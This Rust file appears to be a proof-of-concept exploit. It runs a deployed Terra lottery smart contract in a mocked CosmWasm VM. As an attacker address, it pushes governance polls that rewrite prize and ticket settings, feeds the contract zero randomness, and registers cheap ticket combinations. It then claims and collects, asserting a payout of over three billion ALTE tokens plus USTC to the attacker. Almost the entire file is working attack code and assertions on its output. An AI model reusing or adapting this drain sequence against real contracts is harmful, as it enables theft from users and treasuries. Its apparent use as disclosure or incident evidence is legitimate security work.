#[no_mangle]
pub extern "C" fn __rust_probestack() {}

use cosmwasm_std::{Addr, BankMsg, Binary, Coin, ContractResult, CosmosMsg, Empty, Env, Response, SystemResult, Timestamp, Uint128, WasmMsg, WasmQuery, from_json, to_json_binary};
use cosmwasm_std::testing::{mock_env, mock_info};
use cosmwasm_vm::testing::{MockApi, MockQuerier, MockStorage};
use cosmwasm_vm::{call_execute, call_instantiate, call_query, Backend, Instance, InstanceOptions, Size, GasInfo, BackendResult, Querier as VmQuerier};
use cosmwasm_std::{BankQuery, QueryRequest};
use serde_json::{json, Value};
use std::cell::RefCell;
use std::collections::HashMap;
use std::rc::Rc;

const WASM_PATH: &str = "evidence/code_2029.wasm";
const LOTTERY: &str = "terra1q2k29wwcz055q4ftx4eucsq6tg9wtulprjg75w";
const STAKING: &str = "terra1qkvrf79gvew3f0vl02qjxar4lkqmyaxhkulhe4";
const TERRAND: &str = "terra1s90fm6hmh5n9drvucvv076ldemlqhe032qtjdq";
const ALTE: &str = "terra15tztd7v9cmv0rhyh37g843j8vfuzp8kw0k5lqv";
const LOTA: &str = "terra1ez46kxtulsdv07538fh5ra5xj8l68mu8eg24vr";
const ATTACKER: &str = "terra1attacker000000000000000000000000000";

type Inst = Instance<MockApi, MockStorage, TestQuerier>;

struct TestQuerier {
    inner: MockQuerier,
    bank: Rc<RefCell<HashMap<String, Uint128>>>,
}
impl VmQuerier for TestQuerier {
    fn query_raw(&self, bin_request: &[u8], gas_limit: u64) -> BackendResult<SystemResult<ContractResult<Binary>>> {
        let raw_str = String::from_utf8_lossy(bin_request);
        if raw_str.contains("tax") || raw_str.contains("custom") {
            eprintln!("CUSTOM_QUERY_RAW={}", raw_str);
            // terra-cosmwasm tax rate = 0, tax cap huge (treat as zero tax)
            if raw_str.contains("tax_rate") {
                let res = to_json_binary(&serde_json::json!({"rate":"0.000000000000000000"})).unwrap();
                return (Ok(SystemResult::Ok(ContractResult::Ok(res))), GasInfo::with_externally_used(100_000));
            }
            if raw_str.contains("tax_cap") {
                let res = to_json_binary(&serde_json::json!({"cap":"1000000000000000000"})).unwrap();
                return (Ok(SystemResult::Ok(ContractResult::Ok(res))), GasInfo::with_externally_used(100_000));
            }
        }
        if let Ok(QueryRequest::Bank(BankQuery::Balance { address, denom })) = from_json::<QueryRequest<Empty>>(bin_request) {
            if denom == "uusd" {
                let amount = *self.bank.borrow().get(&address).unwrap_or(&Uint128::zero());
                let res = cosmwasm_std::BalanceResponse { amount: Coin { denom: denom.clone(), amount } };
                return (Ok(SystemResult::Ok(ContractResult::Ok(to_json_binary(&res).unwrap()))), GasInfo::with_externally_used(100_000));
            }
        }
        self.inner.query_raw(bin_request, gas_limit)
    }
}

fn env_at(height: u64, time: u64) -> Env {
    let mut env = mock_env();
    env.block.height = height;
    env.block.time = Timestamp::from_seconds(time);
    env.block.chain_id = "columbus-5".to_string();
    env.contract.address = Addr::unchecked(LOTTERY);
    env
}

fn make_instance(bank: Rc<RefCell<HashMap<String, Uint128>>>) -> Inst {
    let wasm = std::fs::read(WASM_PATH).expect("read code_2029.wasm");
    let api = MockApi::default();
    let mut querier = MockQuerier::new(&[]);
    querier.update_wasm(|q| match q {
        WasmQuery::Smart { contract_addr, msg } => {
            let m = String::from_utf8_lossy(msg);
            if contract_addr == STAKING {
                if m.contains("\"state\"") {
                    let v = json!({
                        "global_index": "0.000391866410296679",
                        "total_balance": "255486851971",
                        "prev_reward_balance": "57010882"
                    });
                    return SystemResult::Ok(ContractResult::Ok(Binary::from(serde_json::to_vec(&v).unwrap())));
                }
                if m.contains("\"holder\"") {
                    let v = json!({"address": ATTACKER, "balance": "1", "index": "0", "pending_rewards": "0"});
                    return SystemResult::Ok(ContractResult::Ok(Binary::from(serde_json::to_vec(&v).unwrap())));
                }
            }
            if contract_addr == TERRAND {
                let req: Value = serde_json::from_slice(msg).unwrap_or(json!({}));
                let round = req.get("get_randomness").and_then(|x| x.get("round")).and_then(|x| x.as_u64()).unwrap_or(0);
                // stored live randomness for round 1757969 (base64); deterministic zero randomness for new rounds
                let rand = if round == 1_757_969 { "1aiWXW01EKMQbBM/mvw2ctpZlxZa1VZFk9qIhZnw1lM=".to_string() } else { "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=".to_string() };
                let v = json!({"randomness": rand, "worker": ATTACKER});
                return SystemResult::Ok(ContractResult::Ok(Binary::from(serde_json::to_vec(&v).unwrap())));
            }
            if contract_addr == ALTE {
                let v = json!({"balance": "3096081253"});
                return SystemResult::Ok(ContractResult::Ok(Binary::from(serde_json::to_vec(&v).unwrap())));
            }
            SystemResult::Err(cosmwasm_std::SystemError::UnsupportedRequest { kind: format!("unexpected wasm query to {}: {}", contract_addr, m) })
        }
        _ => SystemResult::Err(cosmwasm_std::SystemError::UnsupportedRequest { kind: "unsupported query".to_string() }),
    });
    let backend = Backend { api, storage: MockStorage::default(), querier: TestQuerier { inner: querier, bank: bank.clone() } };
    Instance::from_code(&wasm, backend, InstanceOptions { gas_limit: 50_000_000_000_000, print_debug: false }, Some(Size::mebi(64))).expect("load code_2029")
}

fn exec(inst: &mut Inst, env: &Env, sender: &str, msg: Value, funds: &[Coin]) -> Result<Response, String> {
    let info = mock_info(sender, funds);
    let bytes = serde_json::to_vec(&msg).unwrap();
    match call_execute::<MockApi, MockStorage, TestQuerier, Empty>(inst, env, &info, &bytes) {
        Ok(ContractResult::Ok(r)) => Ok(r),
        Ok(ContractResult::Err(e)) => Err(e),
        Err(e) => Err(format!("{:?}", e)),
    }
}
fn query(inst: &mut Inst, env: &Env, msg: Value) -> String {
    let bytes = serde_json::to_vec(&msg).unwrap();
    match call_query::<MockApi, MockStorage, TestQuerier>(inst, env, &bytes) {
        Ok(ContractResult::Ok(r)) => String::from_utf8_lossy(r.as_slice()).to_string(),
        Ok(ContractResult::Err(e)) => format!("ERR:{}", e),
        Err(e) => format!("VMERR:{:?}", e),
    }
}

fn main() {
    let bank = Rc::new(RefCell::new(HashMap::new()));
    let mut inst = make_instance(bank.clone());
    let h0 = 31_942_428u64;
    let t0 = 1_798_604_000u64;
    let env0 = env_at(h0, t0);
    let init = json!({
        "denom_stable": "uusd",
        "block_time_play": 1648170048u64,
        "every_block_time_play": 302400u64,
        "poll_default_end_height": 90000u64,
        "terrand_contract_address": TERRAND,
        "loterra_cw20_contract_address": LOTA,
        "loterra_staking_contract_address": STAKING,
        "altered_contract_address": ALTE,
        "holders_bonus_block_time_end": 1624976715u64
    });
    let info = mock_info("terra1deployer0000000000000000000000000000", &[]);
    call_instantiate::<MockApi, MockStorage, TestQuerier, Empty>(&mut inst, &env0, &info, &serde_json::to_vec(&init).unwrap()).expect("instantiate");

    let polls = vec![
        json!({"poll":{"description":"set jackpot 100","proposal":"JackpotRewardPercentage","amount":"100"}}),
        json!({"poll":{"description":"rank6 all prize","proposal":"PrizePerRank","prize_per_rank":[0,0,0,0,0,100]}}),
        json!({"poll":{"description":"ticket price 1 uusd","proposal":"AmountToRegister","amount":"1"}}),
        json!({"poll":{"description":"every block 600s","proposal":"LotteryEveryBlockTime","amount":"600"}}),
        json!({"poll":{"description":"holder fee 20","proposal":"HolderFeePercentage","amount":"20"}}),
    ];
    for p in &polls { exec(&mut inst, &env0, ATTACKER, p.clone(), &[]).expect("create poll"); }
    for id in 1..=5u64 { exec(&mut inst, &env0, ATTACKER, json!({"vote":{"poll_id":id,"approve":true}}), &[]).expect("vote"); }
    let env_early = env_at(h0 + 89_999, t0 + 89_999 * 6);
    let early = exec(&mut inst, &env_early, ATTACKER, json!({"present_poll":{"poll_id":1}}), &[]);
    assert!(early.is_err() && early.unwrap_err().contains("Proposal still in progress"), "early control");
    let env_after = env_at(h0 + 90_001, t0 + 90_001 * 6);
    for id in 1..=5u64 { exec(&mut inst, &env_after, ATTACKER, json!({"present_poll":{"poll_id":id}}), &[]).expect("present"); }
    let cfg: Value = serde_json::from_str(&query(&mut inst, &env_after, json!({"config":{}}))).unwrap();
    assert_eq!(cfg["jackpot_percentage_reward"], json!(100));
    assert_eq!(cfg["prize_rank_winner_percentage"], json!([0,0,0,0,0,100]));
    assert_eq!(cfg["price_per_ticket_to_register"], json!("1"));
    assert_eq!(cfg["every_block_time_play"], json!(600));
    assert_eq!(cfg["token_holder_percentage_fee_reward"], json!(20));
    println!("STEP_OK governance config applied");

    // negative controls
    let r = exec(&mut inst, &env_after, ATTACKER, json!({"poll":{"description":"drain","proposal":"SecurityMigration","recipient":ATTACKER}}), &[]);
    assert!(r.is_err(), "restricted poll should fail");
    println!("STEP_OK restricted poll rejected");

    // Seed 1 USTC (1,000,000 uusd) into lottery contract mock balance; Play #1 (round 60 -> 61) uses stored Terrand round 1757969
    bank.borrow_mut().insert(LOTTERY.to_string(), Uint128::from(1_000_000u128));
    let tp = env_after.block.time.seconds();
    let env_play1 = env_at(h0 + 90_010, tp).clone();
    let r1 = exec(&mut inst, &env_play1, ATTACKER, json!({"play":{}}), &[]).expect("play1");
    println!("STEP_OK play1 messages={} attrs={:?}", r1.messages.len(), r1.attributes);
    let cfg: Value = serde_json::from_str(&query(&mut inst, &env_play1, json!({"config":{}}))).unwrap();
    assert_eq!(cfg["lottery_counter"], json!(2));
    let btp1 = cfg["block_time_play"].as_u64().unwrap();
    assert_eq!(btp1, tp + 600);
    let combos: Vec<String> = (0..16).flat_map(|c| {
        let h = format!("{:x}", c);
        [format!("{}0aaaa", h), format!("{}1aaaa", h)]
    }).collect();
    assert_eq!(combos.len(), 32);
    // register 32 combos with 32 uusd
    let env_reg = env_at(h0 + 90_011, tp + 100);
    let funds = vec![Coin { denom: "uusd".into(), amount: Uint128::from(32u128) }];
    exec(&mut inst, &env_reg, ATTACKER, json!({"register":{"address":null,"altered_bonus":null,"combination":combos}}), &funds).expect("register");
    // after play1 fee 100 -> 999,900; after register +32 -> 999,932
    bank.borrow_mut().insert(LOTTERY.to_string(), Uint128::from(999_932u128));
    // second Play at btp1 + 100, uses new Terrand round randomness (all zero -> winning combination 000000)
    let t1 = btp1 + 100;
    let env_play2 = env_at(h0 + 90_100, t1);
    let r2 = exec(&mut inst, &env_play2, ATTACKER, json!({"play":{}}), &[]).expect("play2");
    println!("STEP_OK play2 messages={}", r2.messages.len());
    let cfg: Value = serde_json::from_str(&query(&mut inst, &env_play2, json!({"config":{}}))).unwrap();
    assert_eq!(cfg["lottery_counter"], json!(3));
    let btp2 = cfg["block_time_play"].as_u64().unwrap();
    assert_eq!(btp2, t1 + 600);
    let jp_s = query(&mut inst, &env_play2, json!({"jackpot_alte":{"lottery_id":2}}));
    let jp: Value = serde_json::from_str(&jp_s).unwrap();
    println!("jackpot_alte_2={}", jp);
    assert_eq!(jp, json!("3096081253"));
    // Claim before block_time_play - 300
    let env_claim = env_at(h0 + 90_101, t1 + 10);
    exec(&mut inst, &env_claim, ATTACKER, json!({"claim":{"addresses":null}}), &[]).expect("claim");
    let w_s = query(&mut inst, &env_claim, json!({"winner":{"lottery_id":2}}));
    let w: Value = serde_json::from_str(&w_s).unwrap();
    println!("winner2={}", w);
    assert!(w["winners"][0]["claims"]["ranks"].to_string().contains("6"));
    // Collect after t1+300 (btp2-300)
    let env_collect = env_at(h0 + 90_200, t1 + 301);
    let rx = exec(&mut inst, &env_collect, ATTACKER, json!({"collect":{"address":null}}), &[]).expect("collect");
    println!("COLLECT_MESSAGES={}", serde_json::to_string(&rx.messages).unwrap());
    println!("COLLECT_ATTRS={:?}", rx.attributes);
    // check ALTE transfer amount in wasm msg and USTC amount in bank msg
    let mut found_alte = false; let mut found_ustc = false;
    for sm in &rx.messages {
        match &sm.msg {
            CosmosMsg::Wasm(WasmMsg::Execute { contract_addr, msg, .. }) => {
                if contract_addr == ALTE {
                    let s = String::from_utf8_lossy(msg);
                    println!("ALTE_MSG={}", s);
                    if s.contains("3096081253") { found_alte = true; }
                }
            }
            CosmosMsg::Bank(BankMsg::Send { to_address, amount }) => {
                println!("BANK_MSG to={} amount={:?}", to_address, amount);
                if to_address == ATTACKER && amount.iter().any(|c| c.denom == "uusd" && c.amount == Uint128::from(799_867u128)) { found_ustc = true; }
            }
            _ => {}
        }
    }
    assert!(found_alte, "ALTE transfer 3,096,081,253 not found");
    assert!(found_ustc, "USTC net payout 799,867 not found");
    println!("POC_FULL_OK deployed code_2029 governance->play->register->claim->collect pays 3,096,081,253 ALTE + 799,867 uusd to attacker");
}
